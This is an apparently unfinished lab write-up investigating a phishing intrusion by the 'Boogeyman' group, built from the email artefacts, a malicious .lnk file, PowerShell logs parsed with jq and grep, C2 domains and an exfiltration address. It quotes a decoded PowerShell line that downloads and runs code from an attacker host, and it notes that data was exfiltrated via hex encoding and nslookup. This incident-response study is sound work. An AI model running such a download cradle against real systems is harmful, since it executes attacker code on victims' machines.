In this room we will analyze the Tactics, Techniques, and Procedures (TTPs) executed by a threat group, beginning with initial access to achieving its objective. 

The artifacts for the investigation include:

* Copy of the phising email
* Powershell Logs
* Packet capture

The tools we have are:

* Thunderbird
* LNKParse3
* Wireshark
* Tshark
* jq

Julianne, a finance employee for Quick Logistics LLC, received a follow-up email regarding an unpaid invoice with a malicious attacked opened on her workstation. The security team flagged the suspicious execution and received addition phishing reports from other employees in the finance department. Based on recent trends the malicious attachment is attributed to a new threat group "Boogeyman". 


![image](https://github.com/user-attachments/assets/982d68de-2384-4d3b-9ee4-6067058c57fe)


Base on the email here are some important artefacts we gather:

* Sender of the phishing email- agriffin@bpakcaging.xyz
* email address of the victim- julianne.westcott@hotmail.com
* The name of the third-party mail relay service used by the attacker- elasticmail
* Name of the file within the encrypted attachment- Invoice_20230103.lnk
* The password of the encrypted attachment-  Invoice2023!

The attachment is .lnk attachment which is a windows shortcut file, definitely not a .pdf or .jpeg we were expecting. we can confirm this by running `file [FILENAME.lnk]`. Since its a binary file, we can use the tool lnkparse and run `lnkparse [FILENAME.lnk]` to see the contents of the file. 

![image](https://github.com/user-attachments/assets/8c909ff6-5917-4b50-8fae-886473d507d9)

There is a encoded command line argument which we can use CyberChef to decode (https://gchq.github.io/CyberChef). Since the command ends in '==' we will try Base64 with UTF-16LE (1200) encoding. 

* `iex (new-object net.webclient).downloadstring('http://files.bpakcaging.xyz/update')`

Now that we have a starting point malicious file execution we can check the PowerShell logs which we have in json format and parse through them with both `jq` and linux commands. 

`cat powershell.json | jq {ScriptBlockText} | grep http`

![image](https://github.com/user-attachments/assets/3602c459-92b5-4d9d-9734-85916d57fd35)

Based on this ouput, we have 2 C2 domains this malixious file was communicating with.

* cdn.bpakcaging.xyz
* files.bpakcaging.xyz

A file was downloaded from github which is a Windows enumeration tool called "seatbelt" "https://github.com/S3cur3Th1sSh1t/PowerSharpPack/blob/master/PowerSharpBinaries/Invoke-Seatbelt.ps1" . Access or pulls to file sharing websites should always be monitored or blocked especially if they are not needed like in finance department. 

Now we want to see if any of the request files were ran on the system, we will jot them down here:

* Invoke-Seatbelt OR Seatbelt
* sb.exe
* sq3.exe
* update

![image](https://github.com/user-attachments/assets/a51debca-f842-4509-86d8-9259c91d416a)

With the command `cat powershell.json | jq {ScriptBlockText} | grep -E  '(sq3|cd )'` (ouput shown above), we see the threat group snooping around before executing a command to extract/view the contents of Microsoft Sticky Notes App perhaps looking for some passwords or where certain sensitive documents could be stored. 

Now that we know the threat group has been snooping aroun we can chkec if any files were extracted, maybe not to the C2 domain but to other destination specifically with IPv4 addresses. Here we can leverage regex parsing with grep for any matches.  

`cat powershell.json | jq {ScriptBlockText} | grep -E '([0-9]{1,3}\.){3}[0-9]{1,3}'`

![image](https://github.com/user-attachments/assets/fa5a4e50-0b54-4400-ac28-931f9ab27f4a)

And Like that we have the data that was exfiltrated,  and the destination IPv4 address.

* 167.71.211.113

Looks like exfiltration IPv4 address is stored in the `$destination` variable. Again we can use RegEx to look for commands executed before and after creating the variable or just search for the `$destination` itself to see if any additional encoding or maybe some clues to how the data was exfiltrated.

`cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[] | {ScriptBlockText}' | grep -E '([0-9]{1,3}\.){3}[0-9]{1,3}' -A 20 -B 20 |  grep -Ev 'Set-StrictMode|null'` 

![image](https://github.com/user-attachments/assets/c1078329-e41d-4a01-b8c1-cb9d81af9f19)

The Threat actor used hex encoding and the nslookup tool for exfiltration.

TBC....





